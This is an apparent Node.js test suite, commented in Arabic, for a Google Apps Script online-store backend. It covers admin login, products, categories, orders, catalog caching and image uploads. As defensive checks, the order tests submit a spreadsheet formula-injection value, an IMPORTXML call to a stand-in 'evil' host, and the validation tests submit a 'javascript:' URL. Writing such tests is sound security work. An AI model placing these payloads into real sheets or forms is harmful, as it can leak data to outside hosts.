/* اختبارات Code.gs: تعمل على المحاكي (tests/gas-emulator.js) وتشغّل الكود الحقيقي */
const test = require("node:test"), assert = require("node:assert/strict");
const { createRuntime } = require("./gas-emulator");

const PROPS = { ADMIN_USERNAME: "boss", ADMIN_PASSWORD: "S3cret-pass!", ADMIN_TOKEN: "x".repeat(48) };
function fresh() { const rt = createRuntime({ props: Object.assign({}, PROPS) }); rt.run("setup()"); return rt; }
function admin(rt) { const r = rt.post({ action: "login", username: "boss", password: PROPS.ADMIN_PASSWORD }); assert.ok(r.success, JSON.stringify(r)); return r.data.token; }
const A = (rt, token, action, extra) => rt.post(Object.assign({ action, token }, extra || {}));
const png = Buffer.alloc(300, 1).toString("base64");

test("setup: ينشئ كل التبويبات والأعمدة ويثبّت المشغّل ويزرع الإعدادات", () => {
  const rt = fresh();
  ["Products", "Categories", "Articles", "Pages", "Settings", "Orders"].forEach(n => assert.ok(rt.sheets.get(n), "missing " + n));
  assert.deepEqual(rt.sheets.get("Products").data[0].slice(0, 3), ["id", "name", "category"]);
  assert.ok(rt.sandbox.ScriptApp.getProjectTriggers().some(t => t.getHandlerFunction() === "onSheetEdit"));
  const keys = rt.sheetRows("Settings").slice(1).map(r => r[0]);
  assert.ok(keys.includes("promoText") && keys.includes("decrementStockOnOrder"));
});

test("setup: آمن عند التكرار ولا يحذف بيانات موجودة ولا يعيد ترتيب الأعمدة", () => {
  const rt = createRuntime({ props: Object.assign({}, PROPS) });
  const sh = rt.sandbox.SpreadsheetApp.getActiveSpreadsheet().insertSheet("Products");
  sh.getRange(1, 1, 1, 4).setValues([["id", "name", "price", "ملاحظات خاصة"]]);
  sh.getRange(2, 1, 1, 4).setValues([["7", "دمية", 99, "لا تحذف"]]);
  rt.run("setup()"); rt.run("setup()");
  assert.deepEqual(sh.data[0].slice(0, 4), ["id", "name", "price", "ملاحظات خاصة"]);
  assert.deepEqual(sh.data[1].slice(0, 4), ["7", "دمية", 99, "لا تحذف"]);
  assert.ok(sh.data[0].includes("category") && sh.data[0].filter(h => h === "category").length === 1);
  assert.equal(rt.sheetRows("Settings").filter(r => r[0] === "promoText").length, 1);
  assert.equal(rt.sandbox.ScriptApp.getProjectTriggers().length, 1);
  // المنتج القديم (بلا status) لا يظهر للعامة حتى يفعّله المدير؛ ويظهر في لوحة الإدارة
  const t = admin(rt);
  assert.equal(A(rt, t, "products").data.length, 1);
});

test("المصادقة: دخول صحيح/خاطئ، جلسة موقّعة، انتهاء، تلاعب، قفل بعد محاولات فاشلة", () => {
  const rt = fresh();
  assert.equal(rt.post({ action: "login", username: "boss", password: "bad" }).code, "bad_credentials");
  const t = admin(rt);
  assert.ok(A(rt, t, "dashboard").success);
  assert.equal(A(rt, t + "x", "dashboard").code, "auth");
  assert.equal(A(rt, "", "dashboard").code, "auth");
  assert.equal(A(rt, "wrong-token-value", "dashboard").code, "auth");
  assert.ok(A(rt, PROPS.ADMIN_TOKEN, "dashboard").success, "ADMIN_TOKEN المباشر للاستعمال الآلي");
  rt.advance(7 * 3600 * 1000);
  assert.equal(A(rt, t, "dashboard").code, "auth", "الجلسة تنتهي بعد 6 ساعات");
  const rt2 = fresh();
  for (let i = 0; i < 8; i++) rt2.post({ action: "login", username: "boss", password: "no" });
  assert.equal(rt2.post({ action: "login", username: "boss", password: PROPS.ADMIN_PASSWORD }).code, "locked");
});

test("الحماية: الزوار لا يعدّلون ولا يقرؤون الإداري، والعمليات الإدارية POST فقط", () => {
  const rt = fresh();
  for (const a of ["addProduct", "updateProduct", "deleteProduct", "orders", "dashboard", "uploadImage", "addCategory", "forceSync", "deleteOrder"])
    assert.equal(rt.post({ action: a, name: "x", price: 5 }).code, "auth", a);
  assert.equal(rt.get({ action: "orders" }).code, "bad_action");
  assert.equal(rt.get({ action: "addProduct", name: "x", price: 5 }).code, "bad_action");
  assert.equal(rt.get({ action: "nope" }).code, "bad_action");
  assert.equal(rt.raw("POST", "not json").code, "bad_request");
});

test("المنتجات: إضافة وتعديل وتعطيل وحذف مع انعكاسها على الكتالوج العام", () => {
  const rt = fresh(), t = admin(rt);
  const add = A(rt, t, "addProduct", { name: "سيارة", price: 120, oldPrice: 150, stock: 8, description: "وصف طويل\n[[gif:https://x.test/a.gif]]", image1: "https://lh3.googleusercontent.com/d/abc", featured: true, sortOrder: 2 });
  assert.ok(add.success, JSON.stringify(add)); const id = add.data.id;
  let cat = rt.get({ action: "catalog" }).data;
  assert.equal(cat.products.length, 1);
  const p = cat.products[0];
  assert.equal(p.name, "سيارة"); assert.equal(p.price, 120); assert.equal(p.featured, true);
  assert.equal(p.description, undefined, "الكتالوج الخفيف بلا وصف");
  assert.equal(p.summary, "وصف طويل");
  assert.equal(p.status, "active");
  // تعديل السعر
  assert.ok(A(rt, t, "updateProduct", { id, price: 99 }).success);
  assert.equal(rt.get({ action: "catalog" }).data.products[0].price, 99);
  assert.equal(rt.get({ action: "product", id }).data.description.includes("وصف طويل"), true);
  // تعطيل
  assert.ok(A(rt, t, "setProductStatus", { id, status: "inactive" }).success);
  assert.equal(rt.get({ action: "catalog" }).data.products.length, 0);
  assert.equal(rt.get({ action: "product", id }).code, "not_found");
  assert.equal(A(rt, t, "products", { light: "1" }).data.length, 1, "المدير يرى المعطّل");
  assert.equal(A(rt, t, "products", { light: "1" }).data[0].description, undefined);
  // تفعيل ثم حذف
  assert.ok(A(rt, t, "setProductStatus", { id, status: "active" }).success);
  assert.ok(A(rt, t, "deleteProduct", { id, hard: true }).success);
  assert.equal(A(rt, t, "products").data.length, 0);
  assert.equal(A(rt, t, "deleteProduct", { id }).code, "not_found");
});

test("التحقق من المدخلات", () => {
  const rt = fresh(), t = admin(rt), bad = (o, code) => assert.equal(A(rt, t, "addProduct", Object.assign({ name: "ok", price: 10 }, o)).code, code || "invalid", JSON.stringify(o));
  bad({ price: -5 }); bad({ price: 0 }); bad({ price: "abc" }); bad({ name: "" }); bad({ name: "x".repeat(151) });
  bad({ stock: -1 }); bad({ stock: 1.5 }); bad({ image1: "javascript:alert(1)" }); bad({ image1: "http://insecure/x.png" });
  bad({ status: "hacked" }); bad({ category: "99" }); bad({ oldPrice: -3 });
  assert.equal(rt.sheetRows("Products").length, 1, "لم يُكتب شيء عند فشل التحقق");
});

test("التصنيفات: إضافة، ربط بمنتج، منع حذف تصنيف مستخدم، تظهر في الكتالوج", () => {
  const rt = fresh(), t = admin(rt);
  const c = A(rt, t, "addCategory", { name: "سيارات", order: 1 }); assert.ok(c.success);
  assert.equal(A(rt, t, "addCategory", { name: "سيارات" }).code, "duplicate");
  assert.equal(A(rt, t, "addProduct", { name: "x", price: 5, category: "لا-يوجد" }).code, "invalid");
  const p2 = A(rt, t, "addProduct", { name: "شاحنة", price: 50, stock: 1, category: c.data.id }); assert.ok(p2.success);
  const cat = rt.get({ action: "catalog" }).data;
  assert.equal(cat.categories[0].slug, "سيارات"); assert.equal(cat.products[0].category, c.data.id);
  assert.equal(A(rt, t, "deleteCategory", { id: c.data.id }).code, "in_use");
  A(rt, t, "updateProduct", { id: p2.data.id, category: "" });
  assert.ok(A(rt, t, "deleteCategory", { id: c.data.id }).success);
});

test("المزامنة: نسخة البيانات، notModified، كاش الخادم، وتعديل يدوي في الشيت", () => {
  const rt = fresh(), t = admin(rt);
  A(rt, t, "addProduct", { name: "دمية", price: 10, stock: 3 });
  const c1 = rt.get({ action: "catalog" }).data;
  assert.ok(c1.version);
  assert.equal(rt.get({ action: "catalog", v: c1.version }).data.notModified, true);
  const reads = rt.stats.sheetReads;
  rt.get({ action: "catalog" }); rt.get({ action: "catalog" });
  assert.equal(rt.stats.sheetReads, reads, "الطلبات المتكررة تُخدم من كاش الخادم بدون قراءة الشيت");
  rt.advance(5);
  // المدير يعدّل السعر ← نسخة جديدة
  A(rt, t, "updateProduct", { id: c1.products[0].id, price: 20 });
  const c2 = rt.get({ action: "catalog", v: c1.version }).data;
  assert.notEqual(c2.version, c1.version); assert.equal(c2.products[0].price, 20);
  // تعديل يدوي مباشر في Google Sheets (مثل تغيير السعر في الخلية) ثم تشغيل onSheetEdit
  const sh = rt.sheets.get("Products"), col = sh.data[0].indexOf("price");
  sh.data[1][col] = 35;
  rt.advance(5);
  rt.sandbox.onSheetEdit({ range: { getSheet: () => sh } });
  const c3 = rt.get({ action: "catalog", v: c2.version }).data;
  assert.notEqual(c3.version, c2.version); assert.equal(c3.products[0].price, 35);
  // تعديل ورقة الطلبات لا يرفع النسخة
  rt.advance(5); const v = rt.get({ action: "version" }).data.version;
  rt.sandbox.onSheetEdit({ range: { getSheet: () => rt.sheets.get("Orders") } });
  assert.equal(rt.get({ action: "version" }).data.version, v);
  assert.equal(A(rt, t, "forceSync").success, true);
});

test("الكتالوج العام لا يسرّب إعدادات خاصة أو منتجات معطّلة", () => {
  const rt = fresh(), t = admin(rt);
  A(rt, t, "addProduct", { name: "ظاهر", price: 10, stock: 1 });
  A(rt, t, "addProduct", { name: "مخفي", price: 10, stock: 1, status: "inactive" });
  const cat = rt.get({ action: "catalog" }).data;
  assert.deepEqual(cat.products.map(p => p.name), ["ظاهر"]);
  assert.equal(cat.settings.decrementStockOnOrder, undefined);
  assert.ok(cat.settings.promoText);
  assert.equal(JSON.stringify(cat).includes("ADMIN"), false);
});

test("الطلبات: السعر من الشيت، المخزون، الهاتف، منع التكرار، معادلات الشيت", () => {
  const rt = fresh(), t = admin(rt);
  const id = A(rt, t, "addProduct", { name: "لعبة", price: 100, stock: 3 }).data.id;
  const order = (o) => rt.post(Object.assign({ action: "addOrder", productId: id, price: 1, quantity: 2, customerName: "أحمد علي", phone: "+212 6 12 34 56 78", city: "الرباط", address: "حي النهضة رقم 5" }, o || {}));
  assert.equal(order({ phone: "12345" }).code, "invalid");
  assert.equal(order({ quantity: 4 }).code, "stock");
  assert.equal(order({ quantity: 0 }).code, "invalid");
  assert.equal(order({ productId: "999" }).code, "unavailable");
  assert.equal(order({ customerName: "اب" }).code, "invalid");
  const ok = order(); assert.ok(ok.success, JSON.stringify(ok));
  const dup = order(); assert.equal(dup.data.id, ok.data.id, "نفس الطلب خلال دقيقة لا يتكرر");
  const orders = A(rt, t, "orders").data;
  assert.equal(orders.length, 1);
  assert.equal(orders[0].price, 100, "السعر من الشيت لا من المتصفح");
  assert.equal(orders[0].total, 200); assert.equal(orders[0].phone, "0612345678"); assert.equal(orders[0].status, "new");
  // حقن معادلة: يُخزَّن كنص حرفي
  rt.advance(61000);
  const inj = order({ customerName: '=IMPORTXML("http://evil","//a")', quantity: 1 }); assert.ok(inj.success);
  assert.equal(A(rt, t, "orders").data[0].customerName.startsWith("="), true);
  // الإعداد: إنقاص المخزون
  const prod = rt.sheets.get("Settings"); prod.data.forEach(r => { if (r[0] === "decrementStockOnOrder") r[1] = "true"; });
  rt.advance(61000);
  assert.ok(order({ quantity: 1, phone: "0700000000" }).success);
  assert.equal(A(rt, t, "product", { id }).data.stock, 2);
  // تغيير الحالة والحذف ولوحة المعلومات
  const oid = orders[0].id;
  assert.equal(A(rt, t, "updateOrder", { id: oid, status: "weird" }).code, "invalid");
  assert.ok(A(rt, t, "updateOrder", { id: oid, status: "confirmed" }).success);
  const d = A(rt, t, "dashboard").data;
  assert.equal(d.products, 1); assert.equal(d.orders, 3); assert.equal(d.newOrders, 2); assert.equal(d.sales, 200 + 100 + 100);
  assert.ok(A(rt, t, "deleteOrder", { id: oid }).success);
  assert.equal(A(rt, t, "orders").data.length, 2);
});

test("الصور: رفع صحيح، رفض نوع/حجم/بيانات خاطئة، وحذف صور المنتج المملوكة فقط", () => {
  const rt = fresh(), t = admin(rt);
  assert.equal(A(rt, t, "uploadImage", { mime: "application/pdf", data: png }).code, "invalid");
  assert.equal(A(rt, t, "uploadImage", { mime: "image/png", data: "<script>" }).code, "invalid");
  const up = A(rt, t, "uploadImage", { mime: "image/png", data: png }); assert.ok(up.success);
  assert.match(up.data.url, /^https:\/\/lh3\.googleusercontent\.com\/d\/file/);
  const foreign = { id: "foreign", trashed: false, setTrashed(v) { this.trashed = v; }, getParents: () => ({ hasNext: () => false }) };
  rt.drive.files.set("foreign", foreign);
  const id = A(rt, t, "addProduct", { name: "p", price: 5, stock: 1, image1: up.data.url, image2: "https://lh3.googleusercontent.com/d/foreign" }).data.id;
  A(rt, t, "deleteProduct", { id });
  assert.equal(rt.drive.files.get(up.data.id).trashed, true, "صورتنا تُحذف");
  assert.equal(foreign.trashed, false, "ملف خارج مجلدنا لا يُمس");
});

test("الأخطاء الداخلية لا تسرّب تفاصيل", () => {
  const rt = createRuntime({ props: Object.assign({}, PROPS) });   // بدون setup: لا توجد تبويبات
  const r = rt.get({ action: "catalog" });
  assert.equal(r.success, false); assert.ok(!/at |Error:/.test(r.message));
});

test("صفحات من نحن / تواصل تُزرع مرة واحدة، وحقول صفحة الهبوط تُحفظ", () => {
  const rt = fresh(); rt.run("setup()");
  assert.deepEqual(rt.get({ action: "pages" }).data.map(p => p.slug), ["about", "contact"]);
  assert.match(rt.get({ action: "page", slug: "about" }).data.content, /taja market/);
  const t = admin(rt);
  const id = A(rt, t, "addProduct", { name: "p", price: 5, stock: 1, subtitle: "عنوان فرعي", features: "ميزة 1\nميزة 2" }).data.id;
  const d = rt.get({ action: "product", id }).data;
  assert.equal(d.subtitle, "عنوان فرعي"); assert.equal(d.features, "ميزة 1\nميزة 2");
  assert.equal(rt.get({ action: "catalog" }).data.products[0].features, undefined);
});

test("عامل ثانٍ اختياري: ADMIN_TOKEN عند الدخول", () => {
  const rt = createRuntime({ props: Object.assign({ REQUIRE_ADMIN_TOKEN_LOGIN: "true" }, PROPS) }); rt.run("setup()");
  const l = k => rt.post({ action: "login", username: "boss", password: PROPS.ADMIN_PASSWORD, adminKey: k });
  assert.equal(l(undefined).code, "need_key");
  assert.equal(l("wrong").code, "bad_credentials");
  assert.ok(l(PROPS.ADMIN_TOKEN).success);
});

test("DEPLOY_HOOK: لا شيء بدونه، وبناء فوري ثم تجميع ضمن الفاصل ثم تنفيذ المؤجَّل", () => {
  const rt0 = fresh(); A(rt0, admin(rt0), "addProduct", { name: "p", price: 5 }); assert.equal(rt0.fetched.length, 0);
  assert.equal(A(rt0, admin(rt0), "buildStatus").data.configured, false);
  const rt = createRuntime({ props: Object.assign({ DEPLOY_HOOK: "https://hook.test/secret", BUILD_GAP_SECONDS: "60" }, PROPS) });
  rt.run("setup()"); const t = admin(rt);
  const n0 = rt.fetched.length;                       // setup نفسه قد يطلق بناءً أول
  A(rt, t, "addProduct", { name: "a", price: 5 }); A(rt, t, "addProduct", { name: "b", price: 6 });
  A(rt, t, "addProduct", { name: "c", price: 7 });
  assert.ok(rt.fetched.length - n0 <= 1, "التغييرات المتتالية لا تولّد بناءً لكل تغيير");
  assert.equal(A(rt, t, "buildStatus").data.pending, true);
  assert.equal(JSON.stringify(A(rt, t, "buildStatus")).includes("secret"), false, "الرابط لا يُسرَّب");
  rt.run("processBuildQueue()"); const before = rt.fetched.length;       // الفاصل لم ينقضِ
  rt.advance(61000); rt.run("processBuildQueue()");
  assert.equal(rt.fetched.length, before + 1); assert.equal(A(rt, t, "buildStatus").data.pending, false);
  assert.equal(rt.fetched[0].o.method, "post");
});
